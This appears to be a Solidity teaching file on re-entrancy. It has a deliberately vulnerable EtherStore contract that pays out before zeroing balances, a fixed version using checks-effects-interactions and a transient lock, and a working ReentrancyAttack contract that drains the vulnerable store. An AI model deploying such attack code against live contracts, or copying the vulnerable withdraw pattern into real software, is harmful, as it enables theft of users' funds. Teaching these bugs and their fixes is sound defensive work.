// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/**
 * @title Lesson 01 - Re-Entrancy
 * @notice Adapted from Solidity by Example (https://solidity-by-example.org/hacks/re-entrancy/), MIT.
 *
 * WARNING: EtherStore is INTENTIONALLY VULNERABLE. Do not deploy it.
 *
 * THE BUG
 *   EtherStore sends Ether *before* it updates the caller's balance.
 *   Sending Ether to a contract runs that contract's `receive()` function,
 *   which can call `withdraw()` again while the balance is still non-zero.
 *
 * THE ATTACK
 *   1. Alice and Bob each deposit 1 ETH.
 *   2. Attacker deposits 1 ETH and calls withdraw().
 *   3. EtherStore sends 1 ETH -> Attack.receive() -> withdraw() again ... until
 *      EtherStore is empty. Only then is the attacker's balance set to 0.
 *
 * THE FIX (EtherStoreFixed)
 *   - Checks-Effects-Interactions: zero the balance BEFORE the external call.
 *   - A re-entrancy lock. Here we use a `transient` variable (Solidity >= 0.8.28,
 *     EIP-1153): it lives only for the current transaction, so the lock is much
 *     cheaper than a normal storage-based ReentrancyGuard.
 */

interface IEtherStore {
    function deposit() external payable;
    function withdraw() external;
}

contract EtherStore is IEtherStore {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "No balance");

        // INTERACTION before EFFECT -> re-entrancy window
        (bool sent,) = msg.sender.call{value: bal}("");
        require(sent, "Failed to send Ether");

        balances[msg.sender] = 0;
    }
}

contract EtherStoreFixed is IEtherStore {
    mapping(address => uint256) public balances;

    // Transient storage: automatically reset to false at the end of every transaction
    bool transient locked;

    modifier nonReentrant() {
        require(!locked, "No re-entrancy");
        locked = true;
        _;
        locked = false;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external nonReentrant {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "No balance");

        balances[msg.sender] = 0; // EFFECT first

        (bool sent,) = msg.sender.call{value: bal}(""); // INTERACTION last
        require(sent, "Failed to send Ether");
    }
}

contract ReentrancyAttack {
    IEtherStore public immutable store;
    uint256 public constant AMOUNT = 1 ether;

    constructor(address _store) {
        store = IEtherStore(_store);
    }

    // Called every time the store sends us Ether -> re-enter while funds remain
    receive() external payable {
        if (address(store).balance >= AMOUNT) {
            store.withdraw();
        }
    }

    function attack() external payable {
        require(msg.value >= AMOUNT, "Send 1 ETH");
        store.deposit{value: AMOUNT}();
        store.withdraw();
    }
}
